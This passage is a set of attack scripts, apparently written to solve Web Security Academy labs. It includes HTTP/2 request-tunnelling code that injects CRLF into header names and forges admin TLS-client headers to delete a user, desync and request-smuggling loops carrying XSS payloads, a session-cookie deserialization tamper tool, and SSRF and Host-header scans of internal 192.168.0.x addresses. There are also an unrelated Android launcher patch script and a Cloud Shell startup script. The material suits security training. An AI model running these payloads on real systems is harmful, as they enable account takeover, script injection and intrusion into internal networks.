        "X-SSL-VERIFIED: 1\r\n"
        "X-SSL-CLIENT-CN: administrator\r\n"
        "X-FRONTEND-KEY: 3279888462342129\r\n"
        "\r\n"
    )

    headers = [
        (":method", "HEAD"),
        (":authority", LAB_HOST),
        (":scheme", "https"),
        (":path", path_for_shortresponse),
        (injected_name, "xyz"),
    ]

    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=True)
    s.sendall(conn.data_to_send())

    s.settimeout(8)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

resp = run("/login")
print(resp.decode(errors="replace"))
```

===== tunnel3.py =====
```
import h2.connection, h2.config, socket, ssl

LAB_HOST = "0a77008d03a2aae48204249f001d005a.web-security-academy.net"

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
conn = h2.connection.H2Connection(config=config)
conn.initiate_connection()
s.sendall(conn.data_to_send())

injected_name = (
    "foo: bar\r\n"
    "\r\n"
    "GET /admin/delete?username=carlos HTTP/1.1\r\n"
    "X-SSL-VERIFIED: 1\r\n"
    "X-SSL-CLIENT-CN: administrator\r\n"
    "X-FRONTEND-KEY: 3279888462342129\r\n"
    "\r\n"
)

headers = [
    (":method", "HEAD"),
    (":authority", LAB_HOST),
    (":scheme", "https"),
    (":path", "/login"),
    (injected_name, "xyz"),
]

sid = conn.get_next_available_stream_id()
conn.send_headers(sid, headers, end_stream=True)
s.sendall(conn.data_to_send())

s.settimeout(8)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
s.close()
print(data.decode(errors="replace"))
```

===== tunnel_xss2.py =====
```
import h2.connection, h2.config, h2.events, socket, ssl

LAB_HOST = "0aad00b404a13c9b80687613005c008d.web-security-academy.net"

def run(cachebuster, padding_len):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    padding = "A" * padding_len
    path_value = (
        f"/?cachebuster={cachebuster} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"\r\n"
        f"GET /resources?<script>alert(1)</script>{padding} HTTP/1.1\r\n"
        f"Foo: bar"
    )

    headers = [
        (":method", "HEAD"),
        (":authority", LAB_HOST),
        (":scheme", "https"),
        (":path", path_value),
    ]
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=True)
    s.sendall(conn.data_to_send())

    s.settimeout(8)
    raw = b""
    body = b""
    resp_headers = []
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            raw += chunk
            try:
                events = conn.receive_data(chunk)
                for e in events:
                    if isinstance(e, h2.events.ResponseReceived):
                        resp_headers = e.headers
                    if isinstance(e, h2.events.DataReceived):
                        body += e.data
            except h2.exceptions.ProtocolError:
                pass
    except socket.timeout:
        pass
    s.close()
    return resp_headers, body, raw

headers, body, raw = run(cachebuster=3, padding_len=9000)
print("HEADERS:", headers)
print()
print("BODY LEN:", len(body))
idx = raw.find(b"alert(1)")
if idx != -1:
    print(">>> FOUND PAYLOAD in raw bytes at", idx)
    print(raw[max(0,idx-200):idx+100].decode(errors="replace"))
else:
    print("payload not found in raw bytes, decoded body preview:")
    print(body.decode(errors="replace")[:1000])
```

===== tunnel_xss.py =====
```
import h2.connection, h2.config, h2.events, socket, ssl

LAB_HOST = "0aad00b404a13c9b80687613005c008d.web-security-academy.net"

def run(cachebuster, padding_len):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    padding = "A" * padding_len
    path_value = (
        f"/?cachebuster={cachebuster} HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"\r\n"
        f"GET /resources?<script>alert(1)</script>{padding} HTTP/1.1\r\n"
        f"Foo: bar"
    )

    headers = [
        (":method", "HEAD"),
        (":authority", LAB_HOST),
        (":scheme", "https"),
        (":path", path_value),
    ]
    sid = conn.get_next_available_stream_id()
    conn.send_headers(sid, headers, end_stream=True)
    s.sendall(conn.data_to_send())

    s.settimeout(8)
    body = b""
    resp_headers = []
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            events = conn.receive_data(chunk)
            for e in events:
                if isinstance(e, h2.events.ResponseReceived):
                    resp_headers = e.headers
                if isinstance(e, h2.events.DataReceived):
                    body += e.data
                if isinstance(e, h2.events.StreamEnded):
                    raise StopIteration
    except (StopIteration, socket.timeout):
        pass
    s.close()
    return resp_headers, body

headers, body = run(cachebuster=3, padding_len=9000)
print(headers)
print()
print(body.decode(errors="replace")[:1500])
```

===== writeonly.py =====
```
import os, re, base64, gzip
J = os.path.expanduser('~/sr3-launcher/app/src/main/java/com/sr3launcher')
A = os.path.expanduser('~/sr3-launcher/app/src/main/assets')
os.makedirs(A, exist_ok=True)
open(os.path.join(A, 'prefs_template.xml'), 'wb').write(gzip.decompress(base64.b64decode(open(os.path.expanduser('~/tpl.b64')).read())))

def edit(path, old, new, count=1):
    s = open(path, encoding='utf-8').read()
    assert s.count(old) == count, (os.path.basename(path), s.count(old), count, old[:60])
    open(path, 'w', encoding='utf-8').write(s.replace(old, new))

L = os.path.join(J, 'LauncherActivity.java')
F = os.path.join(J, 'Fs.java')

edit(L, 'import java.io.ByteArrayOutputStream;', 'import java.io.ByteArrayOutputStream;\nimport java.io.File;')

old_read = r'''    private String readXml() {
        try {
            byte[] d = Fs.read(prefPath);
            return d == null ? null : new String(d, "UTF-8");
        } catch (Exception e) {
            return null;
        }
    }
'''
new_read = r'''    /** True when the game's own file could not be read and a stored copy is used instead. */
    private boolean usingFallback;

    private String readXml() {
        usingFallback = false;
        try {
            byte[] d = Fs.read(prefPath);
            if (d != null) return new String(d, "UTF-8");
        } catch (Exception ignored) { }
        String fb = readFallback();
        if (fb != null) usingFallback = true;
        return fb;
    }

    private File fallbackFile() {
        return new File(getFilesDir(), "last_applied_" + Integer.toHexString(prefPath.hashCode()) + ".xml");
    }

    /** The last file this launcher wrote; otherwise the bundled template (SR3 only). */
    private String readFallback() {
        try {
            File f = fallbackFile();
            if (f.exists() && f.length() > 0) {
                java.io.FileInputStream in = new java.io.FileInputStream(f);
                try { return new String(readAll(in), "UTF-8"); } finally { in.close(); }
            }
        } catch (Exception ignored) { }
        if (!SR3) return null;
        try {
            InputStream in = getAssets().open("prefs_template.xml");
            try { return new String(readAll(in), "UTF-8"); } finally { in.close(); }
        } catch (Exception e) {
            return null;
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[8192];
        int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        return bo.toByteArray();
    }

    private void rememberApplied(String xml) {
        try {
            java.io.FileOutputStream o = new java.io.FileOutputStream(fallbackFile());
            try { o.write(xml.getBytes(java.nio.charset.StandardCharsets.UTF_8)); } finally { o.close(); }
        } catch (Exception ignored) { }
    }

    private boolean writePrefs(String xml) {
        boolean ok = writeBytes(prefPath, xml.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        if (ok) rememberApplied(xml);
        return ok;
    }
'''
edit(L, old_read, new_read)

# never back up a fallback copy as if it were the user's original
edit(L, 'if (!Fs.exists(bakPath)) {\n            try { writeBytes(bakPath,', 'if (!usingFallback && !Fs.exists(bakPath)) {\n            try { writeBytes(bakPath,', 2)

# every save goes through writePrefs
s = open(L, encoding='utf-8').read()
n = s.count('writeBytes(prefPath, xml.getBytes("UTF-8"))')
assert n >= 1, n
open(L, 'w', encoding='utf-8').write(s.replace('writeBytes(prefPath, xml.getBytes("UTF-8"))', 'writePrefs(xml)'))

# status line after loading
edit(L, 'say(Fs.exists(bakPath) ? "Original settings saved, you can restore them." : "Settings loaded.");',
 'say(usingFallback ? "Can\'t read the game\'s settings file, so this shows the last settings saved by the launcher (or the built-in defaults). Saving overwrites the game\'s file.\\n" + Fs.lastReadError() : Fs.exists(bakPath) ? "Original settings saved, you can restore them." : "Settings loaded.");', 2)

# show why cat returned nothing
edit(F, r'''why.append(p).append(": read ").append(d.length).append(" of ").append(expect).append(" bytes\n");''',
 r'''String err = shOut("cat " + q(p) + " 2>&1 >/dev/null");
                why.append(p).append(": read ").append(d.length).append(" of ").append(expect).append(" bytes").append(err.length() > 0 ? " (" + err + ")" : "").append("\n");''')

# fonts without an arrow glyph show it as junk
for f in os.listdir(J):
    p = os.path.join(J, f)
    s = open(p, encoding='utf-8').read()
    t = s.replace(' → ', ' > ').replace('−', '-')
    if t != s: open(p, 'w', encoding='utf-8').write(t)
print('write-only mode applied')
```

===== zerocl2.py =====
```
import socket, ssl, threading, time, requests

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
LAB_URL = f"https://{HOST}/"
PORT = 443

def send_raw(payload: bytes, timeout=8):
    try:
        ctx = ssl.create_default_context()
        sock = socket.create_connection((HOST, PORT), timeout=15)
        s = ctx.wrap_socket(sock, server_hostname=HOST)
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception:
        return b""

smuggled = (
    "GET /post?postId=8 HTTP/1.1\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 5\r\n"
    "\r\n"
    "x=1"
)

stage2_chopped = (
    "OPTIONS / HTTP/1.1\r\n"
    "Content-Length: 123\r\n"
    "X: Y\r\n"
)

stage2_revealed = (
    f"GET /404 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: foo\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)

stage2_full = (stage2_chopped + stage2_revealed + smuggled).encode()

stage1 = (
    f"POST /resources/css/anything HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Connection: keep-alive\r\n"
    f"Content-Length : {len(stage2_chopped.encode())}\r\n"
    "\r\n"
).encode()

def fire_round():
    threads = []
    # fire several stage1+stage2 pairs concurrently to raise odds of backend connection reuse
    for _ in range(8):
        threads.append(threading.Thread(target=send_raw, args=(stage1,)))
        threads.append(threading.Thread(target=send_raw, args=(stage2_full,)))
    for t in threads:
        t.start()
    for t in threads:
        t.join()

def check_solved():
    try:
        r = requests.get(LAB_URL, timeout=10)
        return "is-solved" in r.text
    except Exception:
        return False

print("Starting improved 0.CL loop - checking real lab page for Solved status...")
solved = False
for i in range(120):
    fire_round()
    if i % 5 == 0:
        print(f"...round {i}, checking lab status")
        if check_solved():
            print(">>> SOLVED! Lab banner now shows solved.")
            solved = True
            break
    time.sleep(1)

if not solved:
    print("Not solved yet after 120 rounds (~a few minutes). Checking one more time...")
    if check_solved():
        print(">>> SOLVED on final check!")
    else:
        print("Still not solved. May need more rounds or a tuning pass.")
```

===== zerocl3.py =====
```
import socket, ssl, threading, time, requests

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443
LAB_URL = f"https://{HOST}/"

def send_raw(payload: bytes, timeout=6):
    try:
        ctx = ssl.create_default_context()
        sock = socket.create_connection((HOST, PORT), timeout=10)
        s = ctx.wrap_socket(sock, server_hostname=HOST)
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception:
        return b""

# Request A: early-response gadget with malformed Content-Length (space before colon)
early_template = (
    "GET /resources/css/anything HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length : {CL}\r\n"
    "\r\n"
)

# the fake "nested" requests hidden inside Request B's body
revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)

smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)

tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)

# chopped: Content-Length recalculated to the REAL combined tail length (this is the fix)
chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)

requestB = (chopped.encode() + tail_bytes)
early_cl = len(chopped.encode())
requestA = early_template.format(CL=early_cl).encode()

victim_probe = (
    "GET / HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: foo\r\n"
    "\r\n"
).encode()

hit_event = threading.Event()

def worker_A():
    while not hit_event.is_set():
        send_raw(requestA)

def worker_B():
    while not hit_event.is_set():
        send_raw(requestB)

def check_solved():
    try:
        r = requests.get(LAB_URL, timeout=10)
        return "is-solved" in r.text
    except Exception:
        return False

print("Launching concurrent A/B desync workers (10 each)...")
threads = []
for _ in range(10):
    t = threading.Thread(target=worker_A, daemon=True)
    t.start()
    threads.append(t)
for _ in range(10):
    t = threading.Thread(target=worker_B, daemon=True)
    t.start()
    threads.append(t)

start = time.time()
solved = False
try:
    while time.time() - start < 600:  # up to 10 minutes
        time.sleep(5)
        elapsed = int(time.time() - start)
        if check_solved():
            print(f">>> SOLVED at ~{elapsed}s!")
            solved = True
            break
        else:
            print(f"...{elapsed}s elapsed, not solved yet, still hammering")
finally:
    hit_event.set()

if not solved:
    print("Not solved within 10 minutes. We may need to tune the early-response gadget path or try the HEAD-based variant next.")
else:
    print("Refresh the real lab page to confirm.")
```

===== zerocl4.py =====
```
import socket, ssl, threading, time, requests, collections

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443
LAB_URL = f"https://{HOST}/"

counts = collections.Counter()
lock = threading.Lock()

def send_raw(payload: bytes, timeout=6):
    try:
        ctx = ssl.create_default_context()
        sock = socket.create_connection((HOST, PORT), timeout=10)
        s = ctx.wrap_socket(sock, server_hostname=HOST)
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception as e:
        return str(e).encode()

early_template = (
    "GET /resources/css/anything HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length : {CL}\r\n"
    "\r\n"
)

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)

smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)

tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)

chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)

requestB = (chopped.encode() + tail_bytes)
early_cl = len(chopped.encode())
requestA = early_template.format(CL=early_cl).encode()

hit_event = threading.Event()

def classify_B_response(resp: bytes):
    text = resp.decode(errors="replace")
    if "javascript" in text.lower() or "labheader" in text.lower():
        return "DESYNC_HIT_labheaderJS"
    if "404" in text[:40]:
        return "normal_404_or_whatever"
    if text.strip() == "":
        return "empty_timeout"
    return "other:" + text[:60].replace("\r\n", "|")

def worker_A():
    while not hit_event.is_set():
        send_raw(requestA)
        with lock:
            counts["A_sent"] += 1

def worker_B():
    while not hit_event.is_set():
        resp = send_raw(requestB)
        label = classify_B_response(resp)
        with lock:
            counts["B_sent"] += 1
            counts["B:" + label] += 1

def check_solved():
    try:
        r = requests.get(LAB_URL, timeout=10)
        return "is-solved" in r.text
    except Exception:
        return False

print("Launching instrumented A/B workers (10 each) with response classification...")
threads = []
for _ in range(10):
    t = threading.Thread(target=worker_A, daemon=True); t.start(); threads.append(t)
for _ in range(10):
    t = threading.Thread(target=worker_B, daemon=True); t.start(); threads.append(t)

start = time.time()
solved = False
try:
    while time.time() - start < 600:
        time.sleep(10)
        elapsed = int(time.time() - start)
        with lock:
            snapshot = dict(counts)
        print(f"[{elapsed}s] {snapshot}")
        if check_solved():
            print(f">>> SOLVED at ~{elapsed}s!")
            solved = True
            break
finally:
    hit_event.set()

if not solved:
    print("Not solved within 10 minutes. See the B: counters above - if DESYNC_HIT ever shows a nonzero count, the mechanism IS working and we just need more time/luck for Carlos. If it's always 0, the gadget/offset needs adjusting.")
else:
    print("Refresh the real lab page.")
```

===== zerocl5.py =====
```
import socket, ssl, threading, time, requests, collections

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443
LAB_URL = f"https://{HOST}/"

counts = collections.Counter()
lock = threading.Lock()

def send_raw(payload: bytes, timeout=6):
    try:
        ctx = ssl.create_default_context()
        sock = socket.create_connection((HOST, PORT), timeout=10)
        s = ctx.wrap_socket(sock, server_hostname=HOST)
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception as e:
        return str(e).encode()

early_template = (
    "GET /resources/css/anything HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length : {CL}\r\n"
    "\r\n"
)

revealed = (
    "GET /resources/labheader/js/labHeader.js HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)

smuggled = (
    "GET /post?postId=2 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 3\r\n"
    "\r\n"
    "x=y"
)

tail_bytes = (revealed + smuggled).encode()
real_cl = len(tail_bytes)

chopped = (
    "GET /?Whatever=Iwant HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Content-Length: {real_cl}\r\n"
    "X: Y\r\n"
    "\r\n"
)

requestB = (chopped.encode() + tail_bytes)
early_cl = len(chopped.encode())
requestA = early_template.format(CL=early_cl).encode()

hit_event = threading.Event()

def classify_B_response(resp: bytes):
    text = resp.decode(errors="replace")
    head = text[:200].lower()
    if "javascript" in head or "labheader" in head:
        return "DESYNC_HIT_labheaderJS"
    if "403" in text[:20]:
        return "blocked_403"
    if "200" in text[:20] and "blog-list" in text:
        return "normal_homepage"
    if text.strip() == "":
        return "empty_timeout"
    return "other:" + text[:60].replace("\r\n", "|")

def worker_A():
    while not hit_event.is_set():
        send_raw(requestA)
        with lock:
            counts["A_sent"] += 1

def worker_B():
    while not hit_event.is_set():
        resp = send_raw(requestB)
        label = classify_B_response(resp)
        with lock:
            counts["B_sent"] += 1
            counts["B:" + label] += 1

def check_solved():
    try:
        r = requests.get(LAB_URL, timeout=10)
        return "is-solved" in r.text
    except Exception:
        return False

print("Launching instrumented A/B workers (10 each), Host header fixed...")
threads = []
for _ in range(10):
    t = threading.Thread(target=worker_A, daemon=True); t.start(); threads.append(t)
for _ in range(10):
    t = threading.Thread(target=worker_B, daemon=True); t.start(); threads.append(t)

start = time.time()
solved = False
try:
    while time.time() - start < 600:
        time.sleep(10)
        elapsed = int(time.time() - start)
        with lock:
            snapshot = dict(counts)
        print(f"[{elapsed}s] {snapshot}")
        if check_solved():
            print(f">>> SOLVED at ~{elapsed}s!")
            solved = True
            break
finally:
    hit_event.set()

if not solved:
    print("Not solved within 10 minutes. Check the B: counters - if DESYNC_HIT shows up even once, the mechanism works and we just need more time/luck. If it's all blocked_403 or normal_homepage with zero DESYNC_HIT, we need to adjust further.")
else:
    print("Refresh the real lab page.")
```

===== zerocl.py =====
```
import socket, ssl, threading, time

HOST = "0adf00650463430a805817a4005700f7.web-security-academy.net"
PORT = 443

def open_conn():
    ctx = ssl.create_default_context()
    sock = socket.create_connection((HOST, PORT), timeout=15)
    return ctx.wrap_socket(sock, server_hostname=HOST)

def send_raw(payload: bytes):
    try:
        s = open_conn()
        s.sendall(payload)
        s.settimeout(8)
        data = b""
        try:
            while True:
                chunk = s.recv(65535)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        s.close()
        return data
    except Exception as e:
        return f"ERROR: {e}".encode()

smuggled = (
    "GET /post?postId=8 HTTP/1.1\r\n"
    "User-Agent: a\"/><script>alert(1)</script>\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 5\r\n"
    "\r\n"
    "x=1"
)

stage2_chopped = (
    "OPTIONS / HTTP/1.1\r\n"
    "Content-Length: 123\r\n"
    "X: Y\r\n"
)

stage2_revealed = (
    f"GET /404 HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: foo\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
)

stage2_full = stage2_chopped + stage2_revealed + smuggled

stage1 = (
    f"POST /resources/css/anything HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Connection: keep-alive\r\n"
    f"Content-Length : {len(stage2_chopped.encode())}\r\n"
    "\r\n"
)

victim = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: foo\r\n"
    "\r\n"
)

def round_once(i):
    results = {}
    def t1():
        results['stage1'] = send_raw(stage1.encode())
    def t2():
        results['stage2'] = send_raw(stage2_full.encode())
    def t3():
        results['victim'] = send_raw(victim.encode())
    threads = [threading.Thread(target=fn) for fn in (t1, t2, t3)]
    for th in threads:
        th.start()
    for th in threads:
        th.join()
    victim_resp = results.get('victim', b'').decode(errors='replace')
    if 'alert(1)' in victim_resp:
        print(f"[round {i}] POSSIBLE HIT - alert payload reflected in victim response!")
        return True
    return False

print("Starting 0.CL double-desync loop... this can take a few minutes.")
hit = False
for i in range(300):
    if round_once(i):
        hit = True
        break
    if i % 20 == 0:
        print(f"...attempt {i}")
    time.sleep(0.2)

if not hit:
    print("No clean hit detected after 300 rounds. That's OK for this lab - check the real lab page status directly.")
else:
    print("Done - check the real lab page now.")
```

===== cloudshell_startup.sh =====
```
#!/bin/bash

echo "🚀 Cloud Shell startup script running..."

ACCOUNT=$(gcloud config get-value account 2>/dev/null)

if [ -z "$ACCOUNT" ]; then
    echo "⚠️ Not authenticated. Logging in..."
    gcloud auth login
fi

echo "Your projects:"
gcloud projects list --format="value(projectId, name)"

echo ""
read -p "Enter or paste Project ID: " PROJ_ID

if [ -n "$PROJ_ID" ]; then
    PROJ_ID=$(echo "$PROJ_ID" | sed 's/gcloud config set project //g' | xargs)
    gcloud config set project "$PROJ_ID"
fi
```

===== debug_admin.sh =====
```
#!/bin/bash
TARGET="https://0a7800940489755e809e4e0700ee005b.web-security-academy.net"
JAR=~/cookies.txt
rm -f "$JAR"

# Get login page, extract CSRF token and initial session cookie
LOGIN_PAGE=$(curl -s -k -c "$JAR" "$TARGET/login")
CSRF=$(echo "$LOGIN_PAGE" | grep -oP "name=\"csrf\" value=\"\K[^\"]+")
echo "CSRF token: $CSRF"

# Submit login as wiener:peter, reusing the cookie jar
curl -s -k -b "$JAR" -c "$JAR" -X POST "$TARGET/login" \
  --data-urlencode "csrf=$CSRF" \
  --data-urlencode "username=wiener" \
  --data-urlencode "password=peter" \
  -o /dev/null -w "Login HTTP status: %{http_code}\n"

echo "--- Cookie jar contents ---"
cat "$JAR"

echo "--- Now testing /admin with Host header override ---"
curl -s -k --http1.1 -v -b "$JAR" "$TARGET/admin" -H "Host: 192.168.0.1:8080" --max-time 8 2>&1 | tail -30
echo "---"
curl -s -k --http1.1 -b "$JAR" "$TARGET/admin" --max-time 8
```

===== deser.sh =====
```
#!/usr/bin/env bash
urlencode() { python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$1"; }
urldecode() { python3 -c "import urllib.parse,sys; print(urllib.parse.unquote(sys.argv[1]))" "$1"; }

cmd="${1:-}"
case "$cmd" in
  login)
    base_url="$2"; user="$3"; pass="$4"
    jar=$(mktemp)
    curl -s -c "$jar" -b "$jar" -d "username=$user&password=$pass" "$base_url/login" > /dev/null
    cookie=$(grep -oP '(?<=session\s)\S+' "$jar" | tail -1 || true)
    if [ -z "$cookie" ]; then
      echo "!! No session cookie found in jar after login attempt. Jar contents:"
      cat "$jar"
      exit 1
    fi
    echo "Raw cookie (urlencoded): $cookie"
    echo "Decoded:"
    urldecode "$cookie" | base64 -d 2>/dev/null || urldecode "$cookie"
    rm -f "$jar"
    ;;
  decode)
    urldecode "$2" | base64 -d
    ;;
  encode)
    b64=$(printf '%s' "$2" | base64 -w0)
    urlencode "$b64"
    ;;
  set-bool)
    val="$2"; attr="$3"; newval="$4"
    decoded=$(urldecode "$val" | base64 -d)
    new_decoded=$(echo "$decoded" | perl -pe "s/(s:\d+:\"$attr\";b:)[01];/\${1}${newval};/")
    echo "New decoded object:"
    echo "$new_decoded"
    b64=$(printf '%s' "$new_decoded" | base64 -w0)
    echo "New cookie value:"
    urlencode "$b64"
    ;;
  admin-delete)
    base_url="$2"; cookie="$3"; target_user="$4"
    curl -s -b "session=$cookie" "$base_url/admin/delete?username=$target_user" -o /tmp/deser_resp.html
    echo "Response saved to /tmp/deser_resp.html -- check for success message:"
    grep -i -E "deleted|success|error" /tmp/deser_resp.html || cat /tmp/deser_resp.html | head -30
    ;;
  *)
    echo "Usage: $0 {login|decode|encode|set-bool|admin-delete} ..."
    exit 1
    ;;
esac
```

===== find_admin_ip.sh =====
```
#!/data/data/com.termux/files/usr/bin/bash
LAB="https://0a6900960392149380dcc64100fc0037.web-security-academy.net"
JAR=~/wsjar.txt
OUT=~/scan_results.txt
> "$OUT"

csrf=$(curl -s -c "$JAR" "$LAB/login" | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -b "$JAR" -c "$JAR" -X POST "$LAB/login" \
  --data-urlencode "csrf=$csrf" \
  --data-urlencode "username=wiener" \
  --data-urlencode "password=peter" -o /dev/null

# baseline: a guaranteed-dead IP, to know what "nothing here" looks like
baseline=$(curl -s -m 4 -b "$JAR" \
  --data "productId=1&storeId=1" \
  --data-urlencode "stockApi=http://192.168.99.99:8080/admin" \
  "$LAB/product/stock")
blen=${#baseline}

probe() {
  ip="192.168.0.$1"
  resp=$(curl -s -m 4 -b "$JAR" \
    --data "productId=1&storeId=1" \
    --data-urlencode "stockApi=http://$ip:8080/admin" \
    "$LAB/product/stock")
  len=${#resp}
  if [ "$len" -ne "$blen" ] || echo "$resp" | grep -qiE "admin|loopback|unauthorized"; then
    echo "[$ip] LEN=$len" >> "$OUT"
    echo "$resp" | grep -iE "admin|loopback|unauthorized|error" | head -3 >> "$OUT"
    echo "---" >> "$OUT"
  fi
}
export -f probe
export LAB JAR blen

seq 1 255 | xargs -P 15 -I{} bash -c 'probe {}'

echo "DONE. baseline len=$blen"
cat "$OUT"
```

===== host_probe.sh =====
```
#!/bin/bash
LAB="https://0a6900960392149380dcc64100fc0037.web-security-academy.net"
JAR=~/wsjar.txt
OUT=~/host_probe_results.txt
> "$OUT"

csrf=$(curl -s -c "$JAR" "$LAB/login" | grep -oP 'name="csrf" value="\K[^"]+')
echo "CSRF token grabbed: $csrf"

login_resp=$(curl -s -L -b "$JAR" -c "$JAR" -X POST "$LAB/login" \
  --data-urlencode "csrf=$csrf" \
  --data-urlencode "username=wiener" \
  --data-urlencode "password=peter")

if echo "$login_resp" | grep -q "My Account"; then
  echo "LOGIN OK"
else
  echo "LOGIN FAILED — dumping response:"
  echo "$login_resp" | head -c 500
fi

seq 1 255 | xargs -P 15 -I{} bash -c '
  ip="192.168.0.{}"
  resp=$(curl -s -L -m 4 -b "'"$JAR"'" \
    -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36" \
    -H "Host: $ip:8080" \
    "'"$LAB"'/admin")
  echo "[$ip] LEN=${#resp} -> $(echo "$resp" | head -c 150 | tr "\n" " ")" >> "'"$OUT"'"
'

echo "DONE"
cat "$OUT" | grep -viE "LEN=0$"
```

===== mcp_hunt.sh =====
```
#!/bin/bash
HOST="0adb00a904ad436f804d0d880055008b.web-security-academy.net"
START="${1:-626989}"
END="${2:-1}"
CONC="${3:-50}"
HITFILE="/tmp/hit.txt"
PROGRESS="/tmp/mcp_progress.txt"

> "$HITFILE"
echo "0" > "$PROGRESS"

TOTAL=$((START - END + 1))
